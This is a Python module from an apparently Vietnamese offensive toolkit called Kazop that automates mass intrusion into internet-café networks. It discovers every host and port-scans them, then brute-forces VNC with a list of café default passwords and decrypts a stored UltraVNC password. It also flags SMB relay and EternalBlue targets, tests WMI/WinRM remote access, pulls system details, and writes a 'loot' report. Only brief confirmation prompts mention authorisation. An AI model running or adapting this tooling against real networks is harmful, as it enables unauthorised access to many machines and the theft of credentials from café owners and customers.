"""
Kazop - Module 7: Mass Network Exploitation
Quét và khai thác TOÀN BỘ máy trong mạng phòng NET.
Đếm tổng máy, test xâm nhập từng máy, output tổng hợp.

⚠ CHỈ sử dụng trên hệ thống BẠN ĐƯỢC PHÉP kiểm tra!
"""
import os
import re
import socket
import struct
import time
import subprocess
import threading
import json
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from core.banner import status, header, subheader, table_row, separator, confirm, _c
from core.config import config
from core.utils import (
    timestamp, check_port, grab_banner, run_ps, run_cmd,
    ultravnc_decrypt, save_report,
)


class MachineResult:
    """Result for a single machine in mass scan."""
    def __init__(self, ip):
        self.ip = ip
        self.hostname = None
        self.mac = None
        self.os = None
        self.role = "unknown"  # server / storage / client / router / cashier
        self.status = "unknown"  # online / offline / filtered
        self.open_ports = []
        self.vulns = []
        self.exploited = False
        self.exploit_method = None
        self.access_level = None
        self.server_info = {}
        self.loot = []
        self.errors = []


# ═══════════════════════════════════════════════════════════
# F31 — MASS NETWORK DISCOVERY
# ═══════════════════════════════════════════════════════════
def f31_mass_discovery(scanner):
    """Discover ALL machines in the café network."""
    header("F31 — Mass Network Discovery")

    target = config.get("target_range") or config.get("target")
    if not target:
        status("No target/range set!", "error")
        return []

    # Auto-detect network range
    if "/" not in target and "-" not in target:
        prefix = target.rsplit(".", 1)[0]
        target = f"{prefix}.0/24"
        status(f"Auto-expanded to: {target}", "info")

    status(f"Scanning entire network: {target}", "run")

    # Phase 1: Fast host discovery
    subheader("Phase 1: ARP/ICMP Host Discovery")
    hosts, raw = scanner.host_discovery(target, config["nmap_timing"])

    machines = []
    for h in hosts:
        m = MachineResult(h["ip"])
        m.hostname = h.get("hostname")
        m.mac = h.get("mac")
        m.status = "online"

        # Classify role
        m.role = _classify_role(h["ip"])
        machines.append(m)

    # Count
    from colorama import Fore, Style
    status(f"Total machines found: {len(machines)}", "critical")

    # Role breakdown
    roles = {}
    for m in machines:
        roles.setdefault(m.role, []).append(m.ip)

    print(f"\n  {Fore.YELLOW}═══ NETWORK INVENTORY ═══{Style.RESET_ALL}")
    print(f"  {'Role':<15} {'Count':<8} {'IPs'}")
    print(f"  {'─'*15} {'─'*8} {'─'*40}")
    for role, ips in sorted(roles.items()):
        ips_str = ", ".join(ips[:5])
        if len(ips) > 5:
            ips_str += f" +{len(ips)-5} more"
        color = Fore.RED if role in ("server", "storage") else Fore.CYAN
        print(f"  {color}{role:<15}{Style.RESET_ALL} {len(ips):<8} {ips_str}")

    # Store in config
    config["_mass_machines"] = machines
    config["_mass_online_count"] = len(machines)

    return machines


# ═══════════════════════════════════════════════════════════
# F32 — MASS PORT SCAN
# ═══════════════════════════════════════════════════════════
def f32_mass_portscan(scanner):
    """Fast port scan on ALL discovered machines."""
    header("F32 — Mass Port Scan (All Machines)")

    machines = config.get("_mass_machines", [])
    if not machines:
        status("Run F31 first to discover machines!", "warn")
        return

    status(f"Scanning {len(machines)} machines...", "run")

    # Build target list
    all_ips = " ".join([m.ip for m in machines])

    # Café-specific ports
    cafe_ports = "21,22,23,80,135,139,443,445,1433,3260,3306,3389,4899,5800,5900,8080,8443,9980,9981,16800,16900"

    hosts, raw = scanner._run_xml([
        "-sS", "-sV", "--open", "-p", cafe_ports,
        config["nmap_timing"], "--max-retries", "2",
        "--host-timeout", "30s"
    ] + all_ips.split(), timeout=300)

    # Map results back to machines
    host_map = {h["ip"]: h for h in hosts}

    from colorama import Fore, Style

    vuln_count = 0
    for m in machines:
        if m.ip in host_map:
            h = host_map[m.ip]
            m.open_ports = h.get("ports", [])
            m.os = h.get("os") or m.os
            m.hostname = h.get("hostname") or m.hostname

            # Flag dangerous ports
            for p in m.open_ports:
                port = p["port"]
                if port in (5900, 16900):
                    m.vulns.append(f"VNC open (:{port})")
                    vuln_count += 1
                elif port == 445:
                    m.vulns.append("SMB exposed")
                    vuln_count += 1
                elif port == 3389:
                    m.vulns.append("RDP exposed")
                    vuln_count += 1
                elif port in (9980, 9981):
                    m.vulns.append(f"vDisk protocol (:{port})")
                    vuln_count += 1
                elif port == 3260:
                    m.vulns.append("iSCSI exposed")
                    vuln_count += 1

    # Summary table
    print(f"\n  {Fore.YELLOW}═══ MASS PORT SCAN RESULTS ═══{Style.RESET_ALL}")
    print(f"  {'IP':<18} {'Role':<10} {'Ports':<30} {'Vulns'}")
    print(f"  {'─'*18} {'─'*10} {'─'*30} {'─'*20}")

    for m in machines:
        ports_str = ",".join([str(p["port"]) for p in m.open_ports[:8]])
        if len(m.open_ports) > 8:
            ports_str += f" +{len(m.open_ports)-8}"

        vuln_str = "; ".join(m.vulns[:3]) if m.vulns else "-"

        color = Fore.RED if m.vulns else Fore.GREEN
        print(f"  {m.ip:<18} {m.role:<10} {ports_str:<30} {color}{vuln_str}{Style.RESET_ALL}")

    status(f"Total vulnerabilities flagged: {vuln_count} across {len(machines)} machines", "critical")

    return machines


# ═══════════════════════════════════════════════════════════
# F33 — MASS VNC EXPLOITATION
# ═══════════════════════════════════════════════════════════
def f33_mass_vnc_exploit(scanner):
    """Try VNC access on ALL machines with VNC ports open."""
    header("F33 — Mass VNC Exploitation")

    machines = config.get("_mass_machines", [])
    if not machines:
        status("Run F31 first!", "warn")
        return

    vnc_targets = [m for m in machines if any(
        p["port"] in (5900, 16900, 5800, 16800) for p in m.open_ports
    )]

    if not vnc_targets:
        status("No VNC targets found. Run F32 first.", "info")
        return

    status(f"VNC targets: {len(vnc_targets)} machines", "run")

    if not confirm(f"Attempt VNC exploitation on {len(vnc_targets)} machines?"):
        return

    # Common café passwords
    passwords = ["fnet", "", "admin", "1234", "password", "vnc", "123456",
                 "netcafe", "quannet", "cyber", "abc123"]

    # Try to find password from config files first
    found_password = None
    vnc_configs = [
        r"C:\Program Files (x86)\FNetClient\UltraVNC.ini",
        r"C:\Program Files\UltraVNC\ultravnc.ini",
    ]
    for cfg in vnc_configs:
        if os.path.isfile(cfg):
            from core.utils import parse_vnc_ini
            result = parse_vnc_ini(cfg)
            if result.get("password_decrypted"):
                found_password = result["password_decrypted"]
                status(f"Decrypted VNC password: {found_password}", "critical")
                passwords.insert(0, found_password)
                break

    exploited = []
    failed = []

    from colorama import Fore, Style

    for m in vnc_targets:
        vnc_port = None
        for p in m.open_ports:
            if p["port"] in (16900, 5900):
                vnc_port = p["port"]
                break

        if not vnc_port:
            continue

        status(f"Testing {m.ip}:{vnc_port}...", "run")

        # Banner grab
        banner = grab_banner(m.ip, vnc_port)
        if banner:
            m.server_info["vnc_banner"] = banner.split("\n")[0][:60]

        # Check HTTP VNC viewer
        for hp in (16800, 5800):
            if any(p["port"] == hp for p in m.open_ports):
                hb = grab_banner(m.ip, hp)
                if hb and ("200" in hb or "html" in hb.lower()):
                    m.exploited = True
                    m.exploit_method = f"HTTP VNC viewer :{hp} (no auth needed)"
                    m.access_level = "Full Remote Desktop"
                    m.loot.append(f"http://{m.ip}:{hp}")
                    status(f"  {m.ip} — Web VNC accessible!", "critical")

        # nmap VNC brute (if nmap available)
        if config.get("nmap_path"):
            pwd_list = ",".join(passwords[:6])
            hosts, raw = scanner._run_xml([
                "--script", "vnc-brute",
                "--script-args", f"brute.firstonly=true,passdb={','.join(passwords[:6])}",
                "-p", str(vnc_port), "--host-timeout", "20s",
                m.ip
            ], timeout=30)

            if hosts:
                for h in hosts:
                    for p in h.get("ports", []):
                        brute_result = p.get("scripts", {}).get("vnc-brute", "")
                        if "Valid" in brute_result or "valid" in brute_result:
                            m.exploited = True
                            m.exploit_method = f"VNC brute force on :{vnc_port}"
                            m.access_level = "Full Remote Desktop"
                            m.loot.append(f"VNC credentials found")
                            status(f"  {m.ip} — VNC password cracked!", "critical")

        if m.exploited:
            exploited.append(m)
        else:
            failed.append(m)

    # Results
    print(f"\n  {Fore.YELLOW}═══ MASS VNC EXPLOITATION RESULTS ═══{Style.RESET_ALL}")
    print(f"  {'IP':<18} {'Status':<12} {'Method':<35} {'Access'}")
    print(f"  {'─'*18} {'─'*12} {'─'*35} {'─'*20}")

    for m in exploited:
        print(f"  {Fore.RED}{m.ip:<18}{Style.RESET_ALL} "
              f"{Fore.RED}{'EXPLOITED':<12}{Style.RESET_ALL} "
              f"{str(m.exploit_method or '?'):<35} "
              f"{str(m.access_level or '?')}")

    for m in failed:
        print(f"  {m.ip:<18} {'Protected':<12} {'—':<35} {'—'}")

    status(f"Exploited: {len(exploited)}/{len(vnc_targets)} VNC targets", "critical")

    return exploited


# ═══════════════════════════════════════════════════════════
# F34 — MASS SMB EXPLOITATION
# ═══════════════════════════════════════════════════════════
def f34_mass_smb_exploit(scanner):
    """Check SMB vulns on ALL machines."""
    header("F34 — Mass SMB Exploitation")

    machines = config.get("_mass_machines", [])
    if not machines:
        status("Run F31 first!", "warn")
        return

    smb_targets = [m for m in machines if any(p["port"] == 445 for p in m.open_ports)]

    if not smb_targets:
        status("No SMB targets. Run F32 first.", "info")
        return

    status(f"SMB targets: {len(smb_targets)} machines", "run")

    all_ips = " ".join([m.ip for m in smb_targets])

    # Mass SMB audit
    subheader("SMB Security Audit (all machines)")
    hosts, raw = scanner._run_xml([
        "--script", "smb-security-mode,smb-os-discovery,smb-vuln-ms17-010",
        "-p", "445", config["nmap_timing"],
        "--host-timeout", "30s",
    ] + all_ips.split(), timeout=300)

    host_map = {h["ip"]: h for h in hosts}

    from colorama import Fore, Style

    exploited = []

    for m in smb_targets:
        if m.ip not in host_map:
            continue

        h = host_map[m.ip]
        scripts = h.get("scripts", {})
        for p in h.get("ports", []):
            scripts.update(p.get("scripts", {}))

        # Check signing
        sec = scripts.get("smb-security-mode", "")
        if "not required" in sec.lower():
            m.vulns.append("SMB signing disabled")
            m.exploited = True
            m.exploit_method = m.exploit_method or "SMB Relay (signing disabled)"
            m.access_level = m.access_level or "Relayed credentials"

        # EternalBlue
        eb = scripts.get("smb-vuln-ms17-010", "")
        if "VULNERABLE" in eb.upper():
            m.vulns.append("MS17-010 EternalBlue")
            m.exploited = True
            m.exploit_method = "EternalBlue (MS17-010)"
            m.access_level = "SYSTEM"

        # OS discovery
        os_disc = scripts.get("smb-os-discovery", "")
        if os_disc:
            for line in os_disc.split("\n"):
                line = line.strip()
                if "OS:" in line:
                    m.os = line.split(":", 1)[1].strip()
                elif "Computer name:" in line:
                    m.hostname = line.split(":", 1)[1].strip()
                elif "Workgroup:" in line:
                    m.server_info["workgroup"] = line.split(":", 1)[1].strip()

        # Try net view for share enumeration
        stdout, _, rc = run_cmd(f'net view \\\\{m.ip} 2>&1', timeout=10, shell=True)
        if rc == 0 and stdout:
            shares = [l.strip() for l in stdout.split("\n") if l.strip() and "Disk" in l]
            if shares:
                m.loot.append(f"Shares: {'; '.join(s.split()[0] for s in shares[:5])}")

        if m.exploited:
            exploited.append(m)

    # Results table
    print(f"\n  {Fore.YELLOW}═══ MASS SMB RESULTS ═══{Style.RESET_ALL}")
    print(f"  {'IP':<18} {'OS':<25} {'Vulns':<30} {'Shares'}")
    print(f"  {'─'*18} {'─'*25} {'─'*30} {'─'*20}")

    for m in smb_targets:
        vuln_str = "; ".join(m.vulns[-3:]) if m.vulns else "None"
        loot_str = m.loot[0] if m.loot else "-"
        color = Fore.RED if m.exploited else Fore.GREEN
        print(f"  {color}{m.ip:<18}{Style.RESET_ALL} "
              f"{str(m.os or '?')[:24]:<25} "
              f"{vuln_str[:29]:<30} "
              f"{loot_str[:20]}")

    status(f"SMB exploited: {len(exploited)}/{len(smb_targets)}", "critical")

    return exploited


# ═══════════════════════════════════════════════════════════
# F35 — MASS REMOTE COMMAND EXECUTION
# ═══════════════════════════════════════════════════════════
def f35_mass_remote_exec(scanner):
    """Execute commands on all accessible machines via WMI/PSExec/WinRM."""
    header("F35 — Mass Remote Command Execution")

    machines = config.get("_mass_machines", [])
    if not machines:
        status("Run F31 first!", "warn")
        return

    from colorama import Fore, Style

    status("Testing remote execution methods on all machines...", "run")

    # Methods to try
    results = {}

    for m in machines:
        ip = m.ip
        results[ip] = {"wmi": False, "winrm": False, "psexec": False, "rdp": False}

        # WMI check
        stdout, _, rc = run_ps(
            f'try {{ Get-WmiObject Win32_OperatingSystem -ComputerName {ip} '
            f'-ErrorAction Stop | Select-Object -ExpandProperty Caption }} '
            f'catch {{ "FAIL" }}'
        )
        if stdout and "FAIL" not in stdout and rc == 0:
            results[ip]["wmi"] = True
            m.server_info["os_wmi"] = stdout.strip()
            m.exploited = True
            m.exploit_method = m.exploit_method or "WMI Remote Access"
            m.access_level = m.access_level or "Admin (WMI)"
            status(f"  {ip} — WMI accessible: {stdout.strip()[:50]}", "critical")

        # WinRM check
        stdout, _, rc = run_ps(
            f'try {{ Test-WSMan -ComputerName {ip} -ErrorAction Stop; "OK" }} '
            f'catch {{ "FAIL" }}'
        )
        if stdout and "OK" in stdout:
            results[ip]["winrm"] = True
            m.exploited = True
            m.exploit_method = m.exploit_method or "WinRM Remote Access"
            m.access_level = m.access_level or "Admin (WinRM)"
            status(f"  {ip} — WinRM accessible!", "critical")

        # RDP check
        if any(p["port"] == 3389 for p in m.open_ports):
            results[ip]["rdp"] = True
            m.vulns.append("RDP exposed")
            status(f"  {ip} — RDP port open", "warn")

    # Summary
    wmi_count = sum(1 for r in results.values() if r["wmi"])
    winrm_count = sum(1 for r in results.values() if r["winrm"])
    rdp_count = sum(1 for r in results.values() if r["rdp"])

    print(f"\n  {Fore.YELLOW}═══ REMOTE EXECUTION RESULTS ═══{Style.RESET_ALL}")
    print(f"  WMI accessible:    {Fore.RED}{wmi_count}{Style.RESET_ALL}/{len(machines)}")
    print(f"  WinRM accessible:  {Fore.RED}{winrm_count}{Style.RESET_ALL}/{len(machines)}")
    print(f"  RDP exposed:       {Fore.RED}{rdp_count}{Style.RESET_ALL}/{len(machines)}")

    print(f"\n  {'IP':<18} {'WMI':<8} {'WinRM':<8} {'RDP':<8} {'OS'}")
    print(f"  {'─'*18} {'─'*8} {'─'*8} {'─'*8} {'─'*30}")
    for m in machines:
        r = results.get(m.ip, {})
        wmi = f"{Fore.RED}YES{Style.RESET_ALL}" if r.get("wmi") else f"{Fore.GREEN}no{Style.RESET_ALL}"
        winrm = f"{Fore.RED}YES{Style.RESET_ALL}" if r.get("winrm") else f"{Fore.GREEN}no{Style.RESET_ALL}"
        rdp = f"{Fore.RED}YES{Style.RESET_ALL}" if r.get("rdp") else f"{Fore.GREEN}no{Style.RESET_ALL}"
        print(f"  {m.ip:<18} {wmi:<17} {winrm:<17} {rdp:<17} {str(m.os or '?')[:30]}")

    return results


# ═══════════════════════════════════════════════════════════
# F36 — MASS SYSTEM INFO EXTRACTION
# ═══════════════════════════════════════════════════════════
def f36_mass_sysinfo(scanner):
    """Extract system info from all WMI-accessible machines."""
    header("F36 — Mass System Info Extraction")

    machines = config.get("_mass_machines", [])
    if not machines:
        status("Run F31 first!", "warn")
        return

    # Only WMI-accessible machines
    targets = [m for m in machines if m.exploited and
               m.exploit_method and "WMI" in str(m.exploit_method)]

    if not targets:
        status("No WMI-accessible machines. Run F35 first.", "info")
        # Fall back to all machines for basic info
        targets = [m for m in machines if m.status == "online"]

    from colorama import Fore, Style
    status(f"Extracting info from {len(targets)} machines...", "run")

    info_queries = {
        "OS": "Caption",
        "Build": "BuildNumber",
        "Architecture": "OSArchitecture",
        "Install Date": "InstallDate",
    }

    for m in targets:
        status(f"  Querying {m.ip}...", "run")

        # WMI queries
        for label, prop in info_queries.items():
            stdout, _, rc = run_ps(
                f'try {{ (Get-WmiObject Win32_OperatingSystem -ComputerName {m.ip} '
                f'-ErrorAction Stop).{prop} }} catch {{ "N/A" }}'
            )
            if stdout and rc == 0:
                m.server_info[label] = stdout.strip()

        # CPU
        stdout, _, _ = run_ps(
            f'try {{ (Get-WmiObject Win32_Processor -ComputerName {m.ip} '
            f'-ErrorAction Stop).Name }} catch {{ "N/A" }}'
        )
        if stdout:
            m.server_info["CPU"] = stdout.strip()

        # RAM
        stdout, _, _ = run_ps(
            f'try {{ [math]::Round((Get-WmiObject Win32_ComputerSystem '
            f'-ComputerName {m.ip} -ErrorAction Stop).'
            f'TotalPhysicalMemory/1GB,1) }} catch {{ "N/A" }}'
        )
        if stdout:
            m.server_info["RAM (GB)"] = stdout.strip()

        # GPU
        stdout, _, _ = run_ps(
            f'try {{ (Get-WmiObject Win32_VideoController -ComputerName {m.ip} '
            f'-ErrorAction Stop).Name }} catch {{ "N/A" }}'
        )
        if stdout:
            m.server_info["GPU"] = stdout.strip()

        # Hostname
        stdout, _, _ = run_ps(
            f'try {{ (Get-WmiObject Win32_ComputerSystem -ComputerName {m.ip} '
            f'-ErrorAction Stop).Name }} catch {{ "N/A" }}'
        )
        if stdout:
            m.hostname = stdout.strip()

    # Print inventory
    print(f"\n  {Fore.YELLOW}═══ FULL MACHINE INVENTORY ═══{Style.RESET_ALL}")
    print(f"  {'IP':<16} {'Hostname':<15} {'OS':<20} {'CPU':<25} {'RAM':<6} {'GPU'}")
    print(f"  {'─'*16} {'─'*15} {'─'*20} {'─'*25} {'─'*6} {'─'*25}")

    for m in targets:
        si = m.server_info
        print(f"  {m.ip:<16} "
              f"{str(m.hostname or '?')[:14]:<15} "
              f"{str(si.get('OS', '?'))[:19]:<20} "
              f"{str(si.get('CPU', '?'))[:24]:<25} "
              f"{str(si.get('RAM (GB)', '?')):<6} "
              f"{str(si.get('GPU', '?'))[:25]}")

    return targets


# ═══════════════════════════════════════════════════════════
# F37 — MASS SERVICE/PROCESS AUDIT
# ═══════════════════════════════════════════════════════════
def f37_mass_service_audit(scanner):
    """Audit running services and processes on all machines remotely."""
    header("F37 — Mass Service & Process Audit")

    machines = config.get("_mass_machines", [])
    exploitable = [m for m in machines if m.exploited]

    if not exploitable:
        status("No exploitable machines found. Run F35 first.", "warn")
        return

    from colorama import Fore, Style

    suspicious_names = [
        "xmrig", "lunar", "miner", "cryptonight", "monero",
        "lolminer", "rigel", "nbminer", "phoenixminer", "trex",
    ]

    all_findings = {}

    for m in exploitable:
        status(f"  Auditing {m.ip}...", "run")
        findings = []

        # Remote process list
        stdout, _, rc = run_ps(
            f'try {{ Get-WmiObject Win32_Process -ComputerName {m.ip} '
            f'-ErrorAction Stop | Select-Object Name, ProcessId, '
            f'ExecutablePath | Format-Table -AutoSize | Out-String }} '
            f'catch {{ "FAIL" }}'
        )

        if stdout and "FAIL" not in stdout:
            for name in suspicious_names:
                if name.lower() in stdout.lower():
                    findings.append(f"MINER DETECTED: {name}")
                    m.vulns.append(f"Crypto miner: {name}")

            # Count processes
            proc_lines = [l for l in stdout.split("\n") if l.strip() and not l.startswith("-")]
            m.server_info["Process Count"] = str(len(proc_lines))

        # Remote services check
        stdout, _, rc = run_ps(
            f'try {{ Get-WmiObject Win32_Service -ComputerName {m.ip} '
            f'-ErrorAction Stop | Where-Object {{ $_.State -eq "Running" }} | '
            f'Select-Object Name, DisplayName, PathName | '
            f'Format-Table -AutoSize | Out-String }} catch {{ "FAIL" }}'
        )

        if stdout and "FAIL" not in stdout:
            for name in suspicious_names:
                if name.lower() in stdout.lower():
                    findings.append(f"MINER SERVICE: {name}")

        all_findings[m.ip] = findings

        if findings:
            for f_item in findings:
                status(f"  {m.ip}: {f_item}", "critical")

    # Summary
    miner_machines = [ip for ip, findings in all_findings.items() if findings]

    print(f"\n  {Fore.YELLOW}═══ MASS AUDIT SUMMARY ═══{Style.RESET_ALL}")
    print(f"  Machines audited:  {len(exploitable)}")
    print(f"  Miners found on:   {Fore.RED}{len(miner_machines)}{Style.RESET_ALL} machines")

    return all_findings


# ═══════════════════════════════════════════════════════════
# F38 — MASS INTRUSION FULL AUTO
# ═══════════════════════════════════════════════════════════
def f38_mass_intrusion_auto(scanner):
    """Full automatic intrusion chain on ALL machines."""
    header("⚡ F38 — MASS INTRUSION — FULL AUTO")

    target = config.get("target_range") or config.get("target")
    if not target:
        status("No target set!", "error")
        return

    from colorama import Fore, Back, Style

    print(f"""
  {Back.RED}{Fore.WHITE} ⚠  MASS INTRUSION MODE  ⚠ {Style.RESET_ALL}

  This will:
  1. Discover ALL machines in the network
  2. Port scan every machine
  3. Exploit VNC on all targets
  4. Exploit SMB on all targets
  5. Test remote execution (WMI/WinRM)
  6. Extract system info from all machines
  7. Audit services/miners on all machines
  8. Generate comprehensive report
""")

    if not confirm("Execute mass intrusion? (authorized testing only)"):
        return

    start = time.time()

    # Step 1-2: Discovery + Port Scan
    machines = f31_mass_discovery(scanner)
    if not machines:
        return
    f32_mass_portscan(scanner)

    # Step 3-4: Exploit
    f33_mass_vnc_exploit(scanner)
    f34_mass_smb_exploit(scanner)

    # Step 5-6: Post-exploit
    f35_mass_remote_exec(scanner)
    f36_mass_sysinfo(scanner)

    # Step 7: Audit
    f37_mass_service_audit(scanner)

    elapsed = time.time() - start

    # ═══════════════════════════════════════
    # FINAL REPORT
    # ═══════════════════════════════════════
    header("⚡ MASS INTRUSION FINAL REPORT")

    total = len(machines)
    exploited = [m for m in machines if m.exploited]

    print(f"""
  {Fore.YELLOW}{'═' * 60}{Style.RESET_ALL}
  {Fore.YELLOW}  KAZOP MASS INTRUSION REPORT{Style.RESET_ALL}
  {Fore.YELLOW}{'═' * 60}{Style.RESET_ALL}

  Time:              {elapsed:.1f}s ({elapsed/60:.1f} min)
  Network:           {target}
  Total machines:    {total}
  Exploited:         {Fore.RED}{len(exploited)}{Style.RESET_ALL}/{total} ({len(exploited)/max(total,1)*100:.0f}%)
""")

    # Per-machine summary
    print(f"  {'#':<4} {'IP':<16} {'Role':<10} {'Hostname':<14} {'Exploited':<10} {'Method':<25} {'Vulns'}")
    print(f"  {'─'*4} {'─'*16} {'─'*10} {'─'*14} {'─'*10} {'─'*25} {'─'*20}")

    for i, m in enumerate(machines, 1):
        exp_str = f"{Fore.RED}YES{Style.RESET_ALL}" if m.exploited else f"{Fore.GREEN}no{Style.RESET_ALL}"
        method = str(m.exploit_method or "—")[:24]
        vulns = "; ".join(m.vulns[:2]) if m.vulns else "—"
        print(f"  {i:<4} {m.ip:<16} {m.role:<10} "
              f"{str(m.hostname or '?')[:13]:<14} "
              f"{exp_str:<19} {method:<25} {vulns[:20]}")

    # Generate report file
    report = ["# Kazop Mass Intrusion Report\n"]
    report.append(f"**Network**: {target}")
    report.append(f"**Date**: {timestamp()}")
    report.append(f"**Duration**: {elapsed:.1f}s")
    report.append(f"**Total Machines**: {total}")
    report.append(f"**Exploited**: {len(exploited)}/{total}\n")

    report.append("## Machine Inventory\n")
    report.append("| # | IP | Role | Hostname | Exploited | Method | Vulns |")
    report.append("|---|---|---|---|---|---|---|")

    for i, m in enumerate(machines, 1):
        exp = "YES" if m.exploited else "no"
        vulns = "; ".join(m.vulns[:3]) if m.vulns else "—"
        report.append(
            f"| {i} | {m.ip} | {m.role} | {m.hostname or '?'} | "
            f"{exp} | {m.exploit_method or '—'} | {vulns} |"
        )

    report.append("\n## Detailed Findings\n")
    for m in exploited:
        report.append(f"### {m.ip} ({m.hostname or '?'})")
        report.append(f"- **Role**: {m.role}")
        report.append(f"- **Method**: {m.exploit_method}")
        report.append(f"- **Access Level**: {m.access_level}")
        report.append(f"- **Vulns**: {', '.join(m.vulns)}")
        if m.server_info:
            report.append(f"- **Server Info**:")
            for k, v in m.server_info.items():
                report.append(f"  - {k}: {v}")
        if m.loot:
            report.append(f"- **Loot**: {', '.join(m.loot)}")
        report.append("")

    rpath = save_report(
        f"kazop_mass_{datetime.now().strftime('%Y%m%d_%H%M%S')}.md",
        "\n".join(report)
    )
    status(f"Full report: {rpath}", "ok")

    return machines


# ═══════════════════════════════════════════════════════════
# UTILITY FUNCTIONS
# ═══════════════════════════════════════════════════════════

def _classify_role(ip):
    """Classify a machine's role based on known IPs."""
    target = config.get("target", "")
    storage = config.get("storage_ip", "")
    routers = config.get("router_ips", [])
    cashier = config.get("cashier_ip", "")

    if ip == target:
        return "server"
    elif ip == storage:
        return "storage"
    elif ip in routers:
        return "router"
    elif ip == cashier:
        return "cashier"
    else:
        return "client"


def run_all(scanner):
    """Run all mass exploitation flows."""
    f31_mass_discovery(scanner)
    f32_mass_portscan(scanner)
    f33_mass_vnc_exploit(scanner)
    f34_mass_smb_exploit(scanner)
    f35_mass_remote_exec(scanner)
    f36_mass_sysinfo(scanner)
    f37_mass_service_audit(scanner)
